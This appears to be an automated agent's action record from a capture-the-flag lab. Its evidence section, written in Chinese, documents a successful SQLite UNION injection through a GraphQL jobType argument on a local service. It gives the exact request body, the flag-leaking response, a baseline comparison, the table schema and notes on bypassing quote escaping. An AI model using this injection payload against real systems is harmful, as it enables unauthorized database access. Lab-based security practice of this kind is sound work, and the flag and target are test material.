# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## Flag验证结果\n\n### 正向验证 (iteration 17, packet mode)\n- 请求: POST http://127.0.0.1:32809/graphql/ Content-Type: application/json\n- Body: `{\"query\":\"{ jobs(jobType: \\\"normal' UNION SELECT id,2,description,4 FROM jobs-- \\\") { id type } }\"}`\n- 响应: HTTP 200, `{\"data\": {\"jobs\": [{\"id\": 1, \"type\": \"reactjs\"}, {\"id\": 2, \"type\": \"django\"}, {\"id\": 3, \"type\": \"flag{3c8f1e0c-ed42-4e5f-a038-61d9c40b9fc9}\"}, {\"id\": 4, \"type\": \"angular\"}]}}`\n- Flag来源: jobs表 id=3 行的 description 列\n\n### 负向对照 (iteration 18)\n- 基线请求: `{\"query\":\"{ jobs(jobType: \\\"normal\\\") { id type } }\"}` → `{\"data\": {\"jobs\": []}}` 不含flag\n- 结论: flag仅在UNION注入时回显,非静态返回\n\n### 完整flag\n`flag{3c8f1e0c-ed42-4e5f-a038-61d9c40b9fc9}`\n\n### 表结构\nCREATE TABLE jobs (id INTEGER PRIMARY KEY, name TEXT, type TEXT, description TEXT)\n\n### 注入技术要点\n- SQLite UNION注入,4列查询,第3列映射至GraphQL type字段\n- Packet模式发送原始HTTP请求可绕过工具参数层的引号转义问题","identifier":"flag_verified_evidence","next_movements":[{"content":"Flag验证与对照确认完成","id":"flag_verified_evidence","op":"done"}]}
```

